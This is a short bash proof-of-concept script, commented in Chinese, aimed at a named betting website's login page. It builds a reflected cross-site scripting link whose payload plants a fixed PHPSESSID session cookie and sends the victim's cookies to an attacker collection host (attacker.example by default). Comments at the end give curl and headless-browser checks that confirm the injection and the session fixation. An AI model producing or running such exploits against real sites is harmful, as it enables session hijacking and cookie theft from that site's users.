#!/bin/bash
# 用法: ./poc.sh https://attacker.example
COLLECT="${1:-https://attacker.example}"
PAY='"><svg onload="document.cookie='"'"'PHPSESSID=FIXED_BY_ATTACKER123;path=/'"'"';document.title='"'"'CK:'"'"'+document.cookie;setTimeout(function(){location='"'"''"$COLLECT"'/exfil?c='"'"'+encodeURIComponent(document.cookie)},600);">'
ENC=$(python3 -c "import urllib.parse,sys;print(urllib.parse.quote(sys.argv[1],safe=''))" "$PAY")
echo "https://www.betika.co.tz/lite/login?ref=${ENC}&ck=1"

# 判据
# 1) curl -G --data-urlencode 'ref="><b>x</b>' -d 'ck=1' /lite/login -> 200 且出现 value=""><b>x</b>">
# 2) 带 Cookie: PHPSESSID=<任意值> 请求，响应无 Set-Cookie: PHPSESSID => 会话固定成立
# 3) headless chromium --ignore-certificate-errors --dump-dom 看 title 是否包含 document.cookie